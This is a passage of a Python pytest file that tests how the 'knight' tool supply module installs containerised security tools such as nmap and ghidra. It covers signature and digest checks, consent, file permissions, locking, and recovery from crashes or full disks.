    # refused for its length, and nobody would learn what came. A size that is no number, which read_lock refuses, is not read here at all.
    entry = supply.read_lock("ghidra", repo)
    artifact = next(a for a in entry["artifacts"] if a["name"].endswith(".zip.asc"))
    artifact["size"], caps = size, []
    monkeypatch.setattr(supply, "_open", lambda opener, address, what, cap: caps.append(cap) or io.BytesIO(PAGE))
    row = next(row for row in supply.trust_rows(repo) if row.tool == "ghidra")
    assert "sent the refused bytes again" in supply._asked_again(f"digest mismatch sha256:{GOT}: sha256:{artifact['sha256']}", entry, row)
    assert caps == [supply.MAX_ARTIFACT]


@pytest.mark.parametrize("reason", ["cannot build ghidra: failed to fetch the base image: network unreachable", f"digest mismatch sha256:{GOT}: sha256:{'0' * 64}", ""])
def test_a_build_that_failed_for_another_reason_asks_no_address(repo, monkeypatch, reason):
    monkeypatch.setattr(supply, "_open", lambda *args: pytest.fail("an address was asked"))
    row = next(row for row in supply.trust_rows(repo) if row.tool == "ghidra")
    assert supply._asked_again(reason, supply.read_lock("ghidra", repo), row) == ""


def test_an_install_says_what_it_saw_and_is_failed_all_the_same(repo, store, monkeypatch):
    def asked(reason, entry, row):
        # The build's own reason is in the tools chain by now, so a look that is cut off loses nothing.
        last = supply.tools_entries()[-1]["data"]
        assert (last["tool"], last["reason"]) == (row.tool, reason)
        return f" [{row.tool} {entry['version']} asked]"

    monkeypatch.setattr(supply, "_asked_again", asked)
    store.fail_build = f"digest mismatch sha256:{GOT}: sha256:{'0' * 64}"
    found = install(repo)["zap"]
    assert (found["status"], found["stage"], found["not_installable"]) == ("failed", "build", False)
    assert store.fail_build in found["reason"] and found["reason"].endswith(f" [zap {found['version']} asked]")


def test_a_failed_build_keeps_the_previous_install_and_says_why(repo, store):
    install(repo)
    rows, locked, held = supply.manifest(), supply.machine_lock(), dict(store.images)
    (repo / "containers/nmap" / "NOTICE").write_text("a new file, so the folder needs a new image\n")
    store.fail_build = "failed to fetch the base image: network unreachable"
    found = install(repo)
    assert (found["nmap"]["status"], found["nmap"]["stage"]) == ("failed", "build")
    assert "cannot build nmap: failed to fetch the base image: network unreachable" in found["nmap"]["reason"]
    # An install builds every tool again, so each fails at its own build, in turn, and each keeps its previous install.
    assert {tool: (r["status"], r["stage"]) for tool, r in found.items()} == dict.fromkeys(FOLDERS, ("failed", "build"))
    # A build that failed is not the screen's refusal: the tool can be installed once the build works (T4).
    assert {tool: r["not_installable"] for tool, r in found.items()} == dict.fromkeys(FOLDERS, False)
    assert supply.manifest() == rows and supply.machine_lock() == locked and store.images == held
    last = [e for e in install_entries() if e["data"]["tool"] == "nmap"][-1]
    assert last["kind"] == supply.INSTALL_FAILED
    assert last["data"] == {"tool": "nmap", "version": "7.993", "stage": "build", "reason": found["nmap"]["reason"]}
    # A build Docker reports as done, with no image to show for it, fails at the id and keeps the install too.
    store.fail_build, store.forget_after_build = None, True
    found = install(repo)
    assert (found["nmap"]["status"], found["nmap"]["stage"]) == ("failed", "id")
    assert supply.manifest() == rows and supply.machine_lock() == locked


def _wrong_key(entry, row, *, today=None):
    """A stand-in for supply.fetch whose nmap signature is good and made by a key other than the one the trust row
    pins, refused as supply.verify_openpgp refuses it; every other tool is fetched as `keep` fetches it."""
    if row.tool != "nmap":
        return keep()(entry, row, today=today)
    raise supply.VerifyError(f"{row.tool}: the signature on {TARBALL} does not verify against the pinned key "
                             f"{row.identity}: the good signature's primary key is another key")


@pytest.mark.parametrize("moved", ["status", "license"])
def test_a_yes_holds_what_the_screen_said_and_not_the_lock_alone(repo, store, moved):
    """The screen says of a refused tool only why it is refused, and the install reads the catalog again. A status that turned
    to current while the question stood open, as a git pull in another window does, let a yes to "fetches nothing for it"
    install it, with its source, license and files never shown. No lock moves, so the lock hash did not hold it."""
    given = consent(repo)
    path = repo / "catalog" / "tools.yaml"
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    if moved == "status":
        doc["catalog"]["tools"]["invoke-atomic"]["status"] = "current"
    else:
        doc["catalog"]["tools"]["naabu"]["license"] = "another license"
    path.write_text(yaml.safe_dump(doc, sort_keys=False), encoding="utf-8")
    now = supply.screen(repo)
    assert now.lock_sha256 == given["data"]["lock_sha256"] and now.screen_sha256 != given["data"]["screen_sha256"]
    with pytest.raises(supply.ConsentError, match="what the screen says of these tools moved after the yes, so nothing is installed"):
        supply.install(given, repo, docker=daemons.lanes())
    assert store.built() == [] and supply.manifest() == {} and install_entries() == []
    # A yes to the screen as it stands now installs.
    assert {r["status"] for r in supply.install(consent(repo), repo, docker=daemons.lanes()) if r["tool"] not in REFUSED or (moved, r["tool"]) == ("status", "invoke-atomic")} == {"installed"}


def test_the_install_says_as_each_tool_it_takes_begins_and_ends(repo, store):
    """It said nothing until the last tool was done. The tools the screen already refused are not counted and get no line."""
    given = consent(repo)
    listed = [(tool["tool"], tool["version"]) for tool in given["data"]["tools"]]
    taken = [(tool, version) for tool, version in listed if tool not in REFUSED]
    said: list[tuple[str, int]] = []
    results = supply.install(given, repo, docker=daemons.lanes(), step=lambda line: said.append((line, len(store.built()))))
    assert [line for line, _ in said] == [
        f"{at} of {len(taken)}: {tool} {version} {what}" for at, (tool, version) in enumerate(taken, 1) for what in ("begins", "ends, installed")]
    assert len(listed) == len(taken) + len(REFUSED) == len(results)
    # Each pair stands around that tool's own build, neither before nor after all of them.
    assert all(end[1] > begin[1] for begin, end in zip(said[::2], said[1::2], strict=True)) and said[0][1] == 0, said


@pytest.mark.parametrize("refusal", ["wrong_key", "sha256"])
def test_a_release_that_fails_its_check_keeps_the_previous_install_and_the_command_exits_1(repo, store, monkeypatch,
                                                                                          capsys, refusal):
    # Every install test kept a body that verified, so none showed what an install does with a
    # release that fails its check. A signature by another key, and a body whose SHA-256 is not the lock's, each fail
    # nmap at "verify": its manifest row, machine lock row and image are as they were, the tools after it install, and
    # knight tools install exits 1. The Store builds nothing whose Dockerfile copies an artifact its context lacks, so
    # a verify failure swallowed into a build with nothing verified cannot record nmap installed either.
    from knight import cli

    held, locked = _reinstall_nmap(repo)
    images_before = dict(store.images)
    builds = len([tag for tag in store.built() if tag.startswith("knight-nmap:")])
    monkeypatch.setattr(supply, "fetch", _wrong_key if refusal == "wrong_key" else keep(b"another tarball\n"))
    real_consent, real_install = supply.consent, supply.install
    monkeypatch.setattr(supply, "consent", lambda **kw: real_consent(**kw, root=repo))
    monkeypatch.setattr(supply, "install", lambda entry, root=None, *, docker, today=None, step=None: real_install(
        entry, repo, docker=docker, today=today, step=step))
    monkeypatch.setattr(cli, "_at_a_terminal", lambda: True)
    monkeypatch.setattr(cli, "_typed_yes", lambda question: True)
    entries = len(install_entries())
    assert cli.main(["tools", "install"]) == 1
    lines = capsys.readouterr().out.splitlines()
    # The steps come before every result, and the one of a tool that failed says so.
    steps = [line for line in lines if re.match(r"\d+ of \d+: ", line)]
    assert steps[:2] == [f"1 of {len(FOLDERS)}: nmap 7.993 begins", f"1 of {len(FOLDERS)}: nmap 7.993 ends, not installed"], steps
    assert len(steps) == 2 * len(FOLDERS) and lines.index(steps[-1]) < min(i for i, line in enumerate(lines) if ": installed as " in line)
    shown = {"wrong_key": "does not verify against the pinned key", "sha256": f"artifact {TARBALL}: SHA-256 is "}
    [line] = [line for line in lines if line.startswith("nmap 7.993: ")]
    assert line.startswith("nmap 7.993: not installed, at the verify stage: ") and shown[refusal] in line, line
    _as_they_were(store, held, locked, images_before)
    assert len([tag for tag in store.built() if tag.startswith("knight-nmap:")]) == builds
    taken = [(e["kind"], e["data"]["tool"], e["data"].get("stage")) for e in install_entries()[entries:]]
    assert taken == [(supply.INSTALL_FAILED, "nmap", "verify")] + [
        (supply.INSTALLED, tool, None) for tool in FOLDERS if tool != "nmap"], taken
    for tool, folder in FOLDERS.items():
        if tool != "nmap":
            [line] = [line for line in lines if line.startswith(f"{tool} ") and ": installed as " in line]
            assert f": installed as knight-{folder}:" in line, line


def test_install_never_removes_an_image(repo, store):
    install(repo)
    first = supply.manifest()["nmap"]
    (repo / "containers/nmap" / "NOTICE").write_text("a new file, so the folder needs a new image\n")
    install(repo)
    second = supply.manifest()["nmap"]
    assert second.tag != first.tag and second.image_id != first.image_id
    # The previous image is kept beside the new one; the store fails the test on any command that removes one.
    assert store.images[first.tag][1] == first.image_id and store.images[second.tag][1] == second.image_id
    assert {tuple(args[:2]) if args[0] == "image" else (args[0],) for args in store.sent} == {("image", "inspect"), ("build",)}


def test_the_manifest_is_owner_only_under_the_pinned_home(repo, store):
    assert supply.manifest_path() == paths.home() / "tools" / "manifest.json"
    assert supply.manifest() == {}
    install(repo)
    path = supply.manifest_path()
    assert path.stat().st_mode & 0o777 == 0o600 and path.parent.stat().st_mode & 0o777 == 0o700
    good = path.read_bytes()
    assert set(json.loads(good)) == set(FOLDERS)
    path.chmod(0o644)
    with pytest.raises(supply.ManifestError, match="is not owner-only"):
        supply.manifest()
    path.chmod(0o600)
    path.parent.chmod(0o777)
    with pytest.raises(supply.ManifestError, match="writable by other users"):
        supply.manifest()
    path.parent.chmod(0o700)
    path.unlink()
    path.symlink_to(path.parent / "elsewhere.json")
    with pytest.raises(supply.ManifestError, match="is a symbolic link"):
        supply.manifest()
    path.unlink()
    doc = json.loads(good)
    doc["nmap"]["image_id"] = "latest"
    paths.replace_private(path, json.dumps(doc).encode())
    with pytest.raises(supply.ManifestError, match="image_id"):
        supply.manifest()
    doc = json.loads(good)
    doc["nmap"]["extra"] = 1
    paths.replace_private(path, json.dumps(doc).encode())
    with pytest.raises(supply.ManifestError, match="extra"):
        supply.manifest()


def _dies(fn, code):
    """Run `fn` in a child process that must leave by os._exit(code), as tests/test_reconcile.py does."""
    with warnings.catch_warnings():
        # The child runs only Knight's own code and leaves by os._exit, so a thread of the parent's is never waited on.
        warnings.simplefilter("ignore", DeprecationWarning)
        pid = os.fork()
    if pid == 0:
        try:
            fn()
        finally:
            os._exit(3)
    _, status = os.waitpid(pid, 0)
    assert os.waitstatus_to_exitcode(status) == code


@pytest.mark.parametrize(("name", "when", "installed"), [
    ("install.json", "before", False),
    ("manifest.json", "after", True),
    ("lock.json", "after", True),
])
def test_manifest_and_machine_lock_move_together_or_not_at_all(repo, store, monkeypatch, name, when, installed):
    entry = consent(repo)
    real = paths.replace_private

    def dying(path, data):
        if Path(path).name == name and when == "before":
            os._exit(21)
        real(path, data)
        if Path(path).name == name:
            os._exit(21)

    def child():
        monkeypatch.setattr(paths, "replace_private", dying)
        supply.install(entry, repo, docker=daemons.lanes())

    _dies(child, 21)
    # Killed between the writes, a reader sees both files as they were or both as the install meant them.
    rows, locked = supply.manifest(), supply.machine_lock()
    assert set(rows) == set(locked) == ({"nmap"} if installed else set())
    if installed:
        assert rows["nmap"].lock_entry_sha256 == supply.lock_sha256(locked["nmap"])
        # The record holds nmap's row and the tools chain holds no tool_installed entry for it, so
        # nmap's calls refuse as tool_state_untrusted until an install settles the record.
        assert (_refusal(repo, rows["nmap"]) or "").startswith(f"{supply.UNTRUSTED}: "), _refusal(repo, rows["nmap"])
        assert supply.unheld() == ["nmap"]
    # Settling writes nmap's tool_installed entry first (D2), then both files
    # from the record, and removes it, so the next install finds nothing new to record for nmap: its row, and the
    # time it was built, stay as the dead install meant them.
    supply._settle(repo)
    assert not (supply.machine_lock_path().parent / "install.json").exists()
    settled = supply.manifest()
    assert settled == rows and supply.machine_lock() == locked
    assert [e["data"] for e in install_entries()] == ([rows["nmap"].as_dict()] if installed else [])
    if installed:
        assert _refusal(repo, settled["nmap"]) is None
    # The next install installs the rest.
    install(repo)
    assert set(supply.manifest()) == set(supply.machine_lock()) == set(FOLDERS)
    assert not (supply.machine_lock_path().parent / "install.json").exists()
    if installed:
        assert supply.manifest()["nmap"] == settled["nmap"]


def _refusal(repo: Path, row: supply.ManifestRow) -> str | None:
    """What the run-time check says of a call on `row`'s image, with the id the row records."""
    folder = row.tag.removeprefix("knight-").split(":")[0]
    return supply.installed_refusal(images.build_ref(folder, row.context_sha256), row.image_id, repo)


def test_a_missing_image_refuses_tool_not_installed_and_a_present_image_with_another_id_image_id_moved(repo, store):
    #  The daemon has no image under an installed tool's tag, as
    # after `docker image prune -a` or a Docker reset: the reason is tool_not_installed, naming the cause and knight
    # tools install, never image_id_moved, the code kept for the tamper alert. An image that is there
    # with another id than the manifest's stays image_id_moved. Failed before on the missing image: it was image_id_moved.
    install(repo)
    row = supply.manifest()["nmap"]
    bound = images.build_ref("nmap", row.context_sha256)
    missing = supply.installed_refusal(bound, None, repo)
    assert missing is not None and missing.startswith(f"{supply.NOT_INSTALLED}: build folder nmap "), missing
    assert not missing.startswith(supply.ID_MOVED) and supply.ID_MOVED not in missing, missing
    for named in ("has a row in the manifest", "no image", "knight-nmap:", "prune", "Docker reset",
                  "run knight tools install"):
        assert named in missing, (named, missing)
    other = "sha256:" + "e" * 64
    moved = supply.installed_refusal(bound, other, repo)
    assert moved is not None and moved.startswith(f"{supply.ID_MOVED}: ") and "build folder nmap" in moved, moved
    assert other in moved and row.image_id in moved, moved
    assert supply.installed_refusal(bound, row.image_id, repo) is None


def _killed_before_the_entry(repo: Path, monkeypatch) -> dict[str, supply.ManifestRow]:
    """Kill an install of every tool after nmap's record is written and before its tool_installed entry; returns the
    manifest as a reader finds it then."""
    entry = consent(repo)
    real = supply._tools_append

    def dying(kind, data):
        if kind == supply.INSTALLED and data["tool"] == "nmap":
            os._exit(22)
        return real(kind, data)

    def child():
        monkeypatch.setattr(supply, "_tools_append", dying)
        supply.install(entry, repo, docker=daemons.lanes())

    _dies(child, 22)
    return supply.manifest()


def test_an_install_killed_before_its_chain_entry_leaves_no_tool_live_and_the_next_install_settles_it(repo, store,
                                                                                                     monkeypatch):
    #  The record was once removed before the tool_installed entry was written, so an install killed
    # between the two left nmap's row live with nothing in the tools chain. The record now stays until the chain holds
    # the entry: nmap's calls refuse as tool_state_untrusted (policy, counted), knight doctor names nmap, and the next
    # install writes the entry before the row counts as installed.
    from knight import doctor

    rows = _killed_before_the_entry(repo, monkeypatch)
    assert set(rows) == {"nmap"} and install_entries() == []
    assert (_refusal(repo, rows["nmap"]) or "").startswith(f"{supply.UNTRUSTED}: the install record "), _refusal(
        repo, rows["nmap"])
    assert os.path.lexists(supply.install_record_path()) and supply.unheld() == ["nmap"]
    check = doctor.tools_installed(repo, daemons.lanes())
    assert check.status == doctor.FAIL, check
    assert "so these tools' calls refuse as tool_state_untrusted: nmap;" in check.detail, check
    found = install(repo)
    assert {t: r["status"] for t, r in found.items()} == dict.fromkeys(FOLDERS, "installed")
    assert not os.path.lexists(supply.install_record_path())
    # The entry settling wrote comes first, before this install's own.
    assert install_entries()[0]["data"] == rows["nmap"].as_dict()
    assert supply.manifest()["nmap"] == rows["nmap"] and _refusal(repo, rows["nmap"]) is None


def test_a_record_settled_while_the_tools_chain_takes_no_entry_rolls_the_row_back(repo, store, monkeypatch):
    #  When settling cannot write the missing tool_installed entry, the row is rolled back: taken
    # out of the manifest and the machine lock, so nmap is not installed, and the install goes on with the rest.
    from knight import audit

    _killed_before_the_entry(repo, monkeypatch)
    real = supply._tools_append

    def refusing(kind, data):
        if kind == supply.INSTALLED and data["tool"] == "nmap":
            raise audit.AuditError("the tools chain is locked by another process")
        return real(kind, data)

    monkeypatch.setattr(supply, "_tools_append", refusing)
    found = install(repo)
    assert (found["nmap"]["status"], found["nmap"]["stage"]) == ("failed", "chain"), found["nmap"]
    assert not os.path.lexists(supply.install_record_path())
    assert "nmap" not in supply.manifest() and "nmap" not in supply.machine_lock()
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {"nmap"}
    assert supply.unheld() == []


# --- an install and the calls around it -------------------------------------------------------


def _hold_install_lock(how: int) -> int:
    import fcntl

    folder = paths.private_dir(supply.machine_lock_path().parent)
    fd = os.open(folder / supply.INSTALL_LOCK, os.O_RDWR | os.O_CREAT, 0o600)
    fcntl.flock(fd, how | fcntl.LOCK_NB)
    return fd


def test_work_that_opens_after_the_consent_refuses_the_install(repo, store):
    # The consent is given, then a call starts in an engagement before the install takes its lock: the install
    # checks in_use again under the lock and installs nothing.
    given = consent(repo)
    daemon = {"name": "lanes", "host": "unix:///tmp/test.sock", "id": "test-daemon"}
    from knight import audit

    audit.append("eng-open", "call_started", {"run_id": "r1", "daemon": daemon})
    with pytest.raises(supply.ConsentError, match="a tool may be in use.*engagement eng-open has open work"):
        supply.install(given, repo, docker=daemons.lanes())
    assert store.built() == [] and supply.manifest() == {} and install_entries() == []


@pytest.mark.parametrize("held_by", ["install", "call"])
def test_an_install_refuses_while_another_install_or_a_call_holds_the_install_lock(repo, store, held_by):
    import fcntl

    given = consent(repo)
    fd = _hold_install_lock(fcntl.LOCK_EX if held_by == "install" else fcntl.LOCK_SH)
    try:
        with pytest.raises(supply.ConsentError, match="another knight tools install or a call is running"):
            supply.install(given, repo, docker=daemons.lanes())
    finally:
        os.close(fd)
    assert store.built() == [] and supply.manifest() == {} and install_entries() == []
    # Once it is let go, the same consent installs.
    assert {r["status"] for r in taken(supply.install(given, repo, docker=daemons.lanes()))} == {"installed"}


def test_call_hold_bounds_the_wait_and_refuses_infra_transient_when_an_install_holds_the_lock(monkeypatch):
    # Row 16 (findings-C). call_hold waits on the install lock with a bound (audit.LOCK_SECONDS), as the chain does,
    # not a plain blocking flock that never returns. When knight tools install holds it exclusive past the bound the
    # wait raises audit.LockTimeout, class infra_transient (never counted), naming knight tools install, and the call
    # acquires nothing.
    import fcntl
    import threading

    from knight import audit, failure

    monkeypatch.setattr(audit, "LOCK_SECONDS", 0.5)
    fd = _hold_install_lock(fcntl.LOCK_EX)
    seen: dict[str, object] = {}
    done = threading.Event()

    def waiter() -> None:
        try:
            with supply.call_hold():
                seen["acquired"] = True
        except BaseException as exc:  # noqa: BLE001 - the test inspects whatever call_hold raised
            seen["exc"] = exc
        finally:
            done.set()

    worker = threading.Thread(target=waiter)
    worker.start()
    try:
        assert done.wait(timeout=10), "call_hold did not return within the bound: it waits on the install lock unbounded"
        assert "acquired" not in seen
        assert isinstance(seen.get("exc"), audit.LockTimeout)
        assert seen["exc"].failure_class == failure.INFRA_TRANSIENT  # type: ignore[attr-defined]
        assert "knight tools install" in str(seen["exc"])
    finally:
        os.close(fd)
        worker.join()


def test_call_hold_names_waiting_on_the_install_lock_in_flight(monkeypatch):
    # Row 16 (findings-C). The wait is wrapped in observe.in_flight("waiting on the install lock") so knight status
    # shows why a bound call is unfinished. The record is written for the wait and removed once the lock is held.
    from knight import audit, observe

    call_id = "a" * 32
    observe.bind(call_id, "eng-1")
    seen: dict[str, object] = {}

    def fake_wait(fd: int, operation: int, seconds: float, what: str) -> None:
        seen["records"] = list(observe.read().records)

    monkeypatch.setattr(audit, "wait_lock", fake_wait)
    try:
        with supply.call_hold():
            # Once the lock is held the wait is over and nothing is named in flight.
            assert observe.read().records == []
    finally:
        observe.unbind()
    assert [r["label"] for r in seen["records"]] == ["waiting on the install lock"]  # type: ignore[union-attr]
    assert seen["records"][0]["call_id"] == call_id  # type: ignore[index]


def test_call_hold_takes_the_install_lock_shared_so_a_call_runs_alongside_another(monkeypatch):
    # Row 16 (findings-C). call_hold takes the install lock shared, not exclusive, so a second call may hold it at the
    # same time and calls run alongside each other; only knight tools install (which needs it exclusive) waits. Were
    # the acquire exclusive, this call would block on the shared holder and time out at the bound.
    import fcntl

    from knight import audit

    monkeypatch.setattr(audit, "LOCK_SECONDS", 0.5)
    fd = _hold_install_lock(fcntl.LOCK_SH)
    try:
        with supply.call_hold():
            acquired = True
        assert acquired
    finally:
        os.close(fd)


def test_a_manifest_knight_refuses_fails_each_tool_at_the_record_stage_and_the_install_goes_on(repo, store):
    # A manifest Knight refuses (here one others may read) failed the whole install with an
    # exception, at the first tool, and left no tool_install_failed entry. Each tool now fails alone at "record", the
    # next tool is still built, and the manifest and machine lock stay as they were.
    install(repo)
    path = supply.manifest_path()
    good, locked = path.read_bytes(), supply.machine_lock()
    path.chmod(0o644)
    before = len(install_entries())
    found = install(repo)
    assert {tool: (r["status"], r["stage"]) for tool, r in found.items()} == dict.fromkeys(FOLDERS, ("failed", "record"))
    for tool, r in found.items():
        assert "cannot be recorded" in r["reason"] and "is not owner-only" in r["reason"], (tool, r["reason"])
    added = install_entries()[before:]
    assert [e["kind"] for e in added] == [supply.INSTALL_FAILED] * len(FOLDERS)
    assert {e["data"]["tool"] for e in added} == set(FOLDERS) and {e["data"]["stage"] for e in added} == {"record"}
    assert path.read_bytes() == good
    path.chmod(0o600)
    assert supply.machine_lock() == locked


# --- install errors never crash and never go live unrecorded --------------------------


def _reinstall_nmap(repo: Path) -> tuple[dict, dict]:
    """Install every tool, then move nmap's folder so the next install builds and records nmap again; returns the
    manifest and the machine lock as they were before that next install."""
    install(repo)
    (repo / "containers/nmap" / "NOTE").write_text("a file the next build context holds\n", encoding="utf-8")
    return supply.manifest(), supply.machine_lock()


def _as_they_were(store, held: dict, locked: dict, images_before: dict) -> None:
    assert supply.manifest() == held and supply.machine_lock() == locked
    assert not os.path.lexists(supply.install_record_path())
    for tag, (label, image) in images_before.items():
        assert store.images[tag] == (label, image), tag


def _enospc(name: str, times: int = 1):
    """paths.replace_private as a stand-in that fails with ENOSPC the first `times` writes of the file `name`."""
    import errno

    real = paths.replace_private
    left = [times]

    def replace_private(path, data):
        if Path(path).name == name and left[0] > 0:
            left[0] -= 1
            raise OSError(errno.ENOSPC, "No space left on device", str(path))
        real(path, data)

    return replace_private


@pytest.mark.parametrize("name", ["install.json", "manifest.json", "lock.json"])
def test_a_write_that_fails_on_a_full_disk_takes_the_record_back_and_fails_at_record(repo, store, monkeypatch, name):
    # A replace that fails once install.json holds the new rows used to leave them there, so the
    # manifest and the machine lock served an install that reported failure. The record is now taken back first: the
    # tool fails at "record", its manifest row, machine lock row and image are as they were, and the next tools still
    # install.
    held, locked = _reinstall_nmap(repo)
    images_before = dict(store.images)
    monkeypatch.setattr(paths, "replace_private", _enospc(name))
    found = install(repo)
    refused = found["nmap"]
    assert (refused["status"], refused["stage"]) == ("failed", "record"), refused
    assert "No space left on device" in refused["reason"], refused["reason"]
    _as_they_were(store, held, locked, images_before)
    assert [e["data"]["stage"] for e in install_entries() if e["kind"] == supply.INSTALL_FAILED] == ["record"]
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {"nmap"}


def test_a_record_that_cannot_be_taken_back_is_pending_and_doctor_names_it(repo, store, monkeypatch):
    # When the manifest's replace fails and so does the write that would take the record back, the
    # record holds nmap's new rows and the next install settles them: the tool is reported pending, not failed, the
    # command exits non-zero, and knight doctor names the record.
    from knight import doctor

    held, locked = _reinstall_nmap(repo)
    real = paths.replace_private
    record_writes = []

    def full(path, data):
        if Path(path).name == "install.json":
            record_writes.append(data)
            if len(record_writes) > 1:
                raise OSError(28, "No space left on device", str(path))
        elif Path(path).name == "manifest.json":
            raise OSError(28, "No space left on device", str(path))
        real(path, data)

    monkeypatch.setattr(paths, "replace_private", full)
    found = install(repo)
    assert found["nmap"]["status"] == "pending", found["nmap"]
    assert str(supply.install_record_path()) in found["nmap"]["reason"], found["nmap"]["reason"]
    assert os.path.lexists(supply.install_record_path())
    assert supply.manifest()["nmap"] != held["nmap"]
    monkeypatch.setattr(paths, "replace_private", real)
    check = doctor.tools_installed(repo, daemons.lanes())
    assert f"an install was cut off, and its record {supply.install_record_path()} holds rows" in check.detail, check
    # The pending row is one the tools chain does not hold, so nmap's calls refuse as
    # tool_state_untrusted and doctor names nmap, until the next install writes its entry and settles the record.
    pending = supply.manifest()["nmap"]
    assert (_refusal(repo, pending) or "").startswith(f"{supply.UNTRUSTED}: the install record "), _refusal(repo, pending)
    assert supply.unheld() == ["nmap"]
    assert check.status == doctor.FAIL and "so these tools' calls refuse as tool_state_untrusted: nmap;" in check.detail
    entries = len(install_entries())
    found = install(repo)
    assert found["nmap"]["status"] == "installed", found["nmap"]
    assert install_entries()[entries]["data"] == pending.as_dict()
    assert not os.path.lexists(supply.install_record_path()) and supply.unheld() == []
    assert _refusal(repo, supply.manifest()["nmap"]) is None


def test_a_pending_row_stays_refused_while_the_tools_after_it_install(repo, store, monkeypatch):
    #  Each later tool's record carries the whole manifest, the pending nmap row included, so its
    # removal once the later tool's entry was written made nmap's row live with no entry. The record now stays while it
    # holds a row the tools chain does not: the later tools install, and nmap still refuses until an install settles it.
    _reinstall_nmap(repo)
    real = paths.replace_private
    writes = {"install.json": 0, "manifest.json": 0}

    def full(path, data):
        name = Path(path).name
        if name in writes:
            writes[name] += 1
            if (name, writes[name]) in (("install.json", 2), ("manifest.json", 1)):
                raise OSError(28, "No space left on device", str(path))
        real(path, data)

    monkeypatch.setattr(paths, "replace_private", full)
    (repo / "containers/naabu" / "NOTE").write_text("a file the next build context holds\n", encoding="utf-8")
    found = install(repo)
    assert (found["nmap"]["status"], found["naabu"]["status"]) == ("pending", "installed"), found
    rows = supply.manifest()
    assert os.path.lexists(supply.install_record_path()) and supply.unheld() == ["nmap"]
    assert (_refusal(repo, rows["nmap"]) or "").startswith(f"{supply.UNTRUSTED}: the install record ")
    assert _refusal(repo, rows["naabu"]) is None


@pytest.mark.parametrize("stage", ["chain", "record"])
def test_a_pending_row_stays_refused_when_a_later_tool_is_taken_back(repo, store, monkeypatch, stage):
    # nmap ends pending: its manifest replace fails, then so does the write that would
    # take its record back. naabu then records, and either the tools chain refuses its tool_installed entry or its
    # machine lock replace fails, so naabu's record is taken back to the rows before it, nmap's pending row included.
    # Taking a record back removed install.json whatever it held, which left nmap's row in manifest.json with no
    # tool_installed entry and no record to name it, so nmap's calls ran. The record now stays while it holds a row the
    # tools chain does not, and nmap refuses until an install settles it.
    from knight import audit

    held, _ = _reinstall_nmap(repo)
    real = paths.replace_private
    writes = {"install.json": 0, "manifest.json": 0, "lock.json": 0}
    failing = {("install.json", 2), ("manifest.json", 1)} | ({("lock.json", 1)} if stage == "record" else set())

    def full(path, data):
        name = Path(path).name
        if name in writes:
            writes[name] += 1
            if (name, writes[name]) in failing:
                raise OSError(28, "No space left on device", str(path))
        real(path, data)

    monkeypatch.setattr(paths, "replace_private", full)
    real_append = supply._tools_append

    def refusing(kind, data):
        if stage == "chain" and kind == supply.INSTALLED and data["tool"] == "naabu":
            raise audit.AuditError("the tools chain is locked by another process")
        return real_append(kind, data)

    monkeypatch.setattr(supply, "_tools_append", refusing)
    (repo / "containers/naabu" / "NOTE").write_text("a file the next build context holds\n", encoding="utf-8")
    found = install(repo)
    assert found["nmap"]["status"] == "pending", found["nmap"]
    assert (found["naabu"]["status"], found["naabu"]["stage"]) == ("failed", stage), found["naabu"]
    rows = supply.manifest()
    assert rows["nmap"] != held["nmap"] and rows["naabu"] == held["naabu"]
    assert os.path.lexists(supply.install_record_path()) and supply.unheld() == ["nmap"]
    assert (_refusal(repo, rows["nmap"]) or "").startswith(f"{supply.UNTRUSTED}: the install record "), _refusal(
        repo, rows["nmap"])
    # The next install settles nmap's row: its entry first, then the record goes.
    monkeypatch.setattr(paths, "replace_private", real)
    monkeypatch.setattr(supply, "_tools_append", real_append)
    found = install(repo)
    assert {t: r["status"] for t, r in found.items()} == dict.fromkeys(FOLDERS, "installed"), found
    assert not os.path.lexists(supply.install_record_path()) and supply.unheld() == []


def test_a_row_settling_rolls_back_is_reported_failed_at_chain(repo, store, monkeypatch):
    # A row the settle rolled back, because the tools chain did not take its
    # tool_installed entry, was dropped with no word: the install then reported nmap installed and exited 0. Each
    # dropped tool is now reported failed at "chain", with a tool_install_failed entry, so the command exits 1, before
    # this install's own result for it.
    from knight import audit

    _killed_before_the_entry(repo, monkeypatch)
    real = supply._tools_append
    refused = []

    def refusing_once(kind, data):
        if kind == supply.INSTALLED and data["tool"] == "nmap" and not refused:
            refused.append(data)
            raise audit.AuditError("the tools chain is locked by another process")
        return real(kind, data)

    monkeypatch.setattr(supply, "_tools_append", refusing_once)
    results = taken(supply.install(consent(repo), repo, docker=daemons.lanes()))
    first = results[0]
    assert (first["tool"], first["status"], first["stage"], first["not_installable"]) == ("nmap", "failed", "chain",
                                                                                         False), results
    assert "the tools chain is locked by another process" in first["reason"], first["reason"]
    assert [r["tool"] for r in results[1:]] == list(FOLDERS) and {r["status"] for r in results[1:]} == {"installed"}
    failures = [e["data"] for e in install_entries() if e["kind"] == supply.INSTALL_FAILED]
    assert [(d["tool"], d["stage"]) for d in failures] == [("nmap", "chain")], failures


@pytest.mark.parametrize("why", ["in_use", "not_newest"])
def test_an_install_its_consent_or_in_use_refuses_leaves_the_record_unsettled(repo, store, monkeypatch, why):
    # The settle ran before the consent check and the in_use recheck, so an install that
    # then refused had already written tool_installed entries and rewritten the manifest. It now settles only once
    # both pass: a refused install leaves the record, and the chain, as they were.
    from knight import audit

    _killed_before_the_entry(repo, monkeypatch)
    given = consent(repo)
    if why == "in_use":
        daemon = {"name": "lanes", "host": "unix:///tmp/test.sock", "id": "test-daemon"}
        audit.append("eng-open", "call_started", {"run_id": "r1", "daemon": daemon})
        said = "a tool may be in use"
    else:
        consent(repo)
        said = "is not the newest answer"
    chain = supply.tools_chain().read_bytes()
    record = supply.install_record_path().read_bytes()
    with pytest.raises(supply.ConsentError, match=said):
        supply.install(given, repo, docker=daemons.lanes())
    assert supply.tools_chain().read_bytes() == chain and supply.install_record_path().read_bytes() == record
    assert supply.unheld() == ["nmap"] and install_entries() == [] and store.built() == []


def test_a_tools_chain_that_is_not_text_refuses_the_call_and_fails_doctor_without_a_traceback(repo, store,
                                                                                               monkeypatch):
    # With an install record there, the run-time check reads the tools chain, and a byte
    # that is not UTF-8 raised UnicodeDecodeError out of installed_refusal, so out of images.ready and run._execute, and
    # knight doctor crashed. The call now refuses tool_state_untrusted and doctor fails its tools row.
    from knight import doctor

    rows = _killed_before_the_entry(repo, monkeypatch)
